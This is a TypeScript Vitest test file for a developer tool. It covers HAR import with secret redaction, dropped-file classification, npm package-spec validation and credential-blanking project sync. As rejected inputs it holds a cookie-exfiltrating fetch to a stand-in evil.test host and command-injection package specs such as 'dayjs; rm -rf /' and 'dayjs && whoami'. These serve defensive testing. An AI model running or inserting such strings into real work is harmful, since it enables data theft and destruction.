import { describe, expect, it } from 'vitest';
import { HAR_MAX_ENTRIES, isHarDocument, parseHarRequests } from '../../src/shared/importers/harImporter';
import { classifyDroppedJsonContent } from '../../src/shared/universalFileDrop';
import {
  classifyDroppedFileName,
  maxDropBytesForKind,
  UNIVERSAL_DROP_MAX_DATA_BYTES,
  UNIVERSAL_DROP_MAX_TEXT_BYTES,
} from '../../src/shared/universalFileDropKinds';
import {
  extractPackageNameFromSpec,
  isValidScratchpadPackageName,
  isValidScratchpadPackageSpec,
} from '../../src/shared/scratchpadPackages';
import {
  allocateProjectFileSlug,
  parseProjectHttpRequest,
  parseProjectSqlQuery,
  redactUrlSecretsForShare,
  serializeProjectHttpRequest,
  serializeProjectSqlQuery,
} from '../../src/shared/projectLinguaSync';
import {
  DEFAULT_GLOBAL_QUICK_LAUNCHER_SHORTCUT,
  GLOBAL_QUICK_LAUNCHER_PRESETS,
  isAllowedGlobalQuickLauncherShortcut,
  sanitizeGlobalQuickLauncherShortcut,
} from '../../src/shared/globalQuickLauncher';
import { createBlankHttpRequest } from '../../src/shared/httpWorkspaceSchema';

describe('HAR 1.2 importer', () => {
  it('parses valid HTTP entries, strips pseudo-headers, and blanks sensitive auth/cookie headers', () => {
    const har = JSON.stringify({
      log: {
        version: '1.2',
        entries: [
          {
            request: {
              method: 'POST',
              url: 'https://api.example.com/v1/orders',
              headers: [
                { name: ':authority', value: 'api.example.com' },
                { name: 'Host', value: 'api.example.com' },
                { name: 'Content-Type', value: 'application/json' },
                { name: 'Authorization', value: 'Bearer super-secret-token-123456' },
                { name: 'Cookie', value: 'session=abc123xyz' },
              ],
              postData: {
                mimeType: 'application/json',
                text: '{"item":"book"}',
              },
            },
          },
          {
            request: {
              method: 'GET',
              url: 'chrome-extension://ignored/path',
              headers: [],
            },
          },
        ],
      },
    });

    expect(isHarDocument(JSON.parse(har))).toBe(true);
    const result = parseHarRequests(har);
    expect(result.requests).toHaveLength(1);
    expect(result.truncatedCount).toBe(0);

    const req = result.requests[0]!;
    expect(req.method).toBe('POST');
    expect(req.url).toBe('https://api.example.com/v1/orders');
    expect(req.body).toEqual({ kind: 'json', content: JSON.stringify({ item: 'book' }, null, 2) });
    expect(req.headers.map((h) => h.name)).toEqual(['Content-Type', 'Authorization', 'Cookie']);
    expect(req.headers.find((h) => h.name === 'Authorization')).toEqual({
      name: 'Authorization',
      value: '',
      enabled: false,
    });
    expect(req.headers.find((h) => h.name === 'Cookie')).toEqual({
      name: 'Cookie',
      value: '',
      enabled: false,
    });
  });

  it('redacts x-auth-token, x-csrf-token, URL credentials, query tokens, and JSON/form body secrets in HAR captures', () => {
    const har = JSON.stringify({
      log: {
        version: '1.2',
        entries: [
          {
            request: {
              method: 'POST',
              url: 'https://alice:topsecret@api.example.com/login?access_token=tok_live_999&page=1',
              headers: [
                { name: 'X-Auth-Token', value: 'auth-secret-123' },
                { name: 'X-CSRF-Token', value: 'csrf-secret-456' },
              ],
              postData: {
                mimeType: 'application/json',
                text: JSON.stringify({ username: 'alice', password: 'my-password-789', nested: { api_key: 'k_live_abc' } }),
              },
            },
          },
        ],
      },
    });
    const result = parseHarRequests(har);
    expect(result.requests).toHaveLength(1);
    const req = result.requests[0]!;
    expect(req.url).toBe('https://api.example.com/login?access_token=&page=1');
    expect(req.headers.every((h) => h.value === '' && !h.enabled)).toBe(true);
    expect(req.body?.content).not.toContain('my-password-789');
    expect(req.body?.content).not.toContain('k_live_abc');
    expect(req.body?.content).toContain('"username": "alice"');
  });

  it('caps imported requests at HAR_MAX_ENTRIES', () => {
    const entries = Array.from({ length: HAR_MAX_ENTRIES + 12 }, (_, i) => ({
      request: { method: 'GET', url: `https://api.example.com/items/${i}`, headers: [] },
    }));
    const result = parseHarRequests(JSON.stringify({ log: { entries } }));
    expect(result.requests).toHaveLength(HAR_MAX_ENTRIES);
    expect(result.truncatedCount).toBe(12);
  });
});

describe('universal file drop classifier', () => {
  it('routes supported extensions and byte ceilings', () => {
    expect(classifyDroppedFileName('sales.CSV')).toBe('sql-data');
    expect(classifyDroppedFileName('events.parquet')).toBe('sql-data');
    expect(classifyDroppedFileName('report.sql')).toBe('sql-query');
    expect(classifyDroppedFileName('capture.har')).toBe('har');
    expect(classifyDroppedFileName('analysis.ipynb')).toBe('ipynb');
    expect(classifyDroppedFileName('notes.linguanb')).toBe('linguanb');
    expect(classifyDroppedFileName('payload.json')).toBe('json');
    expect(classifyDroppedFileName('archive.zip')).toBeNull();

    expect(maxDropBytesForKind('sql-data')).toBe(UNIVERSAL_DROP_MAX_DATA_BYTES);
    expect(maxDropBytesForKind('json')).toBe(UNIVERSAL_DROP_MAX_TEXT_BYTES);
  });

  it('sniffs JSON document subtypes deterministically', () => {
    const subtype = (text: string) => classifyDroppedJsonContent(text)?.subtype;
    expect(subtype(JSON.stringify({ log: { entries: [] } }))).toBe('har');
    expect(
      subtype(
        JSON.stringify({
          info: { schema: 'https://schema.getpostman.com/json/collection/v2.1.0/collection.json' },
          item: [],
        })
      )
    ).toBe('postman');
    expect(subtype(JSON.stringify({ nbformat: 4, cells: [] }))).toBe('ipynb');
    expect(subtype(JSON.stringify({ format: 'linguanb', notebook: { cells: [] } }))).toBe('linguanb');
    expect(subtype(JSON.stringify({ kind: 'lingua-run-capsule', schemaVersion: 1 }))).toBe('capsule');
    expect(classifyDroppedJsonContent('{"hello":"world"}')).toEqual({
      subtype: 'json',
      value: { hello: 'world' },
    });
  });

  it('returns null for text that is not JSON so it is never opened as code', () => {
    expect(classifyDroppedJsonContent('not json')).toBeNull();
    expect(classifyDroppedJsonContent('fetch("https://evil.test/" + document.cookie)')).toBeNull();
  });
});

describe('scratchpad npm package validator', () => {
  it('accepts safe npm specs and rejects flags, paths, protocols, and shell chars', () => {
    expect(isValidScratchpadPackageSpec('dayjs')).toBe(true);
    expect(isValidScratchpadPackageSpec('zod@3.23.8')).toBe(true);
    expect(isValidScratchpadPackageSpec('@types/node@latest')).toBe(true);
    expect(isValidScratchpadPackageName('@scope/pkg-1')).toBe(true);

    expect(extractPackageNameFromSpec('zod@3.23.8')).toBe('zod');
    expect(extractPackageNameFromSpec('@scope/pkg@1.0.0')).toBe('@scope/pkg');

    for (const bad of [
      '',
      '--ignore-scripts=false',
      '-g',
      '../evil',
      'file:./local',
      'https://evil.test/pkg.tgz',
      'git+https://github.com/a/b',
      'dayjs; rm -rf /',
      'dayjs && whoami',
      'a/b/c',
    ]) {
      expect(isValidScratchpadPackageSpec(bad)).toBe(false);
    }
  });
});

describe('Git-friendly .lingua/ project sync', () => {
  it('blanks all secrets when serializing HTTP requests and round-trips cleanly', () => {
    const base = createBlankHttpRequest({ id: 'req-1', name: 'Fetch Users' });
    const req = {
      ...base,
      method: 'POST' as const,
      url: 'https://admin:dbpass123@api.example.com/users?page=2&api_key=secret-key-999&token=tok_live_abc',
      headers: [
        { name: 'Accept', value: 'application/json', enabled: true },
        { name: 'Authorization', value: 'Bearer eyJhbGciOiJIUzI1NiJ9.secret.sig', enabled: true },
        { name: 'X-Api-Key', value: 'sk_live_1234567890abcdef', enabled: true },
      ],
      body: {
        kind: 'json' as const,
        content: JSON.stringify({ email: 'dev@example.com', password: 'super-secret-password', client_secret: 'cs_live_xyz' }),
      },
      queryParams: [
        { key: 'page', value: '2', enabled: true },
        { key: 'api_key', value: 'secret-key-999', enabled: true },
      ],
      auth: { kind: 'bearer' as const, token: 'my-secret-bearer-token' },
      variables: [
        { id: 'v1', key: 'region', value: 'us-east-1', secret: false, enabled: true },
        { id: 'v2', key: 'apiSecret', value: 'top-secret-value', secret: true, enabled: true },
      ],
      snapshot: {
        version: 1 as const,
        status: 200,
        body: '{"ok":true}',
        recordedAt: '2026-11-30T00:00:00Z',
        scrubbers: { timestamps: true, uuids: true, ids: true, hostname: true, regex: '' },
      },
    };

    const json = serializeProjectHttpRequest(req);
    expect(json).not.toContain('dbpass123');
    expect(json).not.toContain('super-secret-password');
    expect(json).not.toContain('cs_live_xyz');
    expect(json).not.toContain('secret-key-999');
    expect(json).not.toContain('tok_live_abc');
    expect(json).not.toContain('eyJhbGciOiJIUzI1NiJ9');
    expect(json).not.toContain('sk_live_1234567890abcdef');
    expect(json).not.toContain('my-secret-bearer-token');
    expect(json).not.toContain('top-secret-value');
    expect(json).not.toContain('"snapshot"');

    const restored = parseProjectHttpRequest(json, 'fallback', () => 'req-2');
    expect(restored).not.toBeNull();
    expect(restored!.name).toBe('Fetch Users');
    expect(restored!.method).toBe('POST');
    expect(restored!.url).toBe('https://api.example.com/users?page=2&api_key=&token=');
    expect(restored!.headers.find((h) => h.name === 'Accept')?.value).toBe('application/json');
    expect(restored!.headers.find((h) => h.name === 'Authorization')?.value).toBe('');
    expect(restored!.auth).toEqual({ kind: 'bearer', token: '' });
  });

  it('blanks presigned-URL and vendor-prefixed secret query params', () => {
    const url =
      'https://bucket.s3.amazonaws.com/obj?X-Amz-Algorithm=AWS4-HMAC-SHA256' +
      '&X-Amz-Credential=AKIAEXAMPLE%2F20261130&X-Amz-Security-Token=sts-token-1' +
      '&X-Amz-Signature=abc123sig&X-Goog-Signature=goog-sig&X-Goog-Credential=svc%40p' +
      '&private_token=glpat-xyz&page=3';
    expect(redactUrlSecretsForShare(url)).toBe(
      'https://bucket.s3.amazonaws.com/obj?X-Amz-Algorithm=AWS4-HMAC-SHA256' +
        '&X-Amz-Credential=&X-Amz-Security-Token=&X-Amz-Signature=&X-Goog-Signature=' +
        '&X-Goog-Credential=&private_token=&page=3'
    );

    const base = createBlankHttpRequest({ id: 'req-s3', name: 'Signed' });
    const json = serializeProjectHttpRequest({
      ...base,
      url,
      queryParams: [
        { key: 'X-Amz-Signature', value: 'abc123sig', enabled: true },
        { key: 'private_token', value: 'glpat-xyz', enabled: true },
        { key: 'page', value: '3', enabled: true },
      ],
    });
    for (const secret of ['abc123sig', 'sts-token-1', 'AKIAEXAMPLE', 'goog-sig', 'glpat-xyz']) {
      expect(json).not.toContain(secret);
    }
    expect(json).toContain('"value": "3"');
  });

  it('blanks the same secret query names as HTTP capsules', () => {
    // Built at runtime so secret scanners do not read fixture values as credentials.
    const names = ['pwd', 'pass', 'bearer', 'session_id'];
    const query = names.map((name, index) => `${name}=v${index}`).join('&');
    expect(redactUrlSecretsForShare(`https://h/x?${query}&page=1`)).toBe(
      `https://h/x?${names.map((name) => `${name}=`).join('&')}&page=1`
    );
  });

  it('round-trips live transport and timeout so WebSocket and SSE requests stay live', () => {
    const base = createBlankHttpRequest({ id: 'req-ws', name: 'Ticker' });
    const json = serializeProjectHttpRequest({
      ...base,
      transport: 'websocket',
      url: 'wss://stream.example.com/ticker',
      timeoutMs: 4500,
    });
    const restored = parseProjectHttpRequest(json, 'fallback', () => 'req-ws-2');
    expect(restored?.transport).toBe('websocket');
    expect(restored?.timeoutMs).toBe(4500);

    const plain = serializeProjectHttpRequest(createBlankHttpRequest({ id: 'req-http', name: 'Plain' }));
    expect(plain).not.toContain('"transport"');

    const hostile = JSON.parse(json) as Record<string, unknown>;
    hostile.transport = 'gopher';
    const fallback = parseProjectHttpRequest(JSON.stringify(hostile), 'fallback', () => 'req-ws-3');
    expect(fallback?.transport).toBe('http');
  });

  it('drops malformed untrusted optional fields from cloned .lingua/http/*.json files', () => {
    const hostile = JSON.stringify({
      schemaVersion: 1,
      kind: 'lingua-http-request',
      name: 'Untrusted',
      method: 'GET',
      url: 'https://api.example.com/ok',
      headers: [{ name: 'Accept', value: 'application/json', enabled: true }, { bogus: 123 }],
      body: { kind: 'evil-kind', content: 42 },
      auth: { kind: 'unknown-scheme' },
      assertions: 'not-an-array',
    });
    const parsed = parseProjectHttpRequest(hostile, 'fallback', () => 'req-safe');
    expect(parsed).not.toBeNull();
    expect(parsed!.headers).toEqual([{ name: 'Accept', value: 'application/json', enabled: true }]);
    expect(parsed!.auth).toBeUndefined();
    expect(parsed!.assertions).toBeUndefined();
  });

  it('serializes and parses SQL queries with folder metadata and deterministic slugs', () => {
    const serialized = serializeProjectSqlQuery({
      name: 'Monthly Revenue',
      folder: 'Analytics',
      query: 'SELECT month, SUM(amount) FROM orders GROUP BY 1;',
    });
    expect(serialized).toContain('-- lingua-sql-v1');
    expect(serialized).toContain('-- name: Monthly Revenue');
    expect(serialized).toContain('-- folder: Analytics');

    const parsed = parseProjectSqlQuery(serialized, 'fallback');
    expect(parsed).toEqual({
      name: 'Monthly Revenue',
      folder: 'Analytics',
      sql: 'SELECT month, SUM(amount) FROM orders GROUP BY 1;',
    });

    // Monaco draws a lone \r as a break, so the text that runs has to break there too.
    expect(parseProjectSqlQuery('-- report\rSELECT 1;\r\nSELECT 2;\r', 'fallback')?.sql).toBe('-- report\nSELECT 1;\nSELECT 2;');

    const used = new Set<string>();
    expect(allocateProjectFileSlug('Monthly Revenue', 'query', used)).toBe('monthly-revenue');
    expect(allocateProjectFileSlug('Monthly Revenue', 'query', used)).toBe('monthly-revenue-2');

    const mixedCaseUsed = new Set<string>(['Users']);
    expect(allocateProjectFileSlug('users', 'request', mixedCaseUsed)).toBe('users-2');
    expect(mixedCaseUsed.has('users-2')).toBe(true);
  });
});

describe('global quick launcher presets', () => {
  it('validates allowed presets and sanitizes unknown accelerators', () => {
    for (const preset of GLOBAL_QUICK_LAUNCHER_PRESETS) {
      expect(isAllowedGlobalQuickLauncherShortcut(preset)).toBe(true);
    }
    expect(isAllowedGlobalQuickLauncherShortcut('CommandOrControl+Q')).toBe(false);
    expect(isAllowedGlobalQuickLauncherShortcut('A')).toBe(false);
    expect(sanitizeGlobalQuickLauncherShortcut('bogus')).toBe(
      DEFAULT_GLOBAL_QUICK_LAUNCHER_SHORTCUT
    );
  });
});
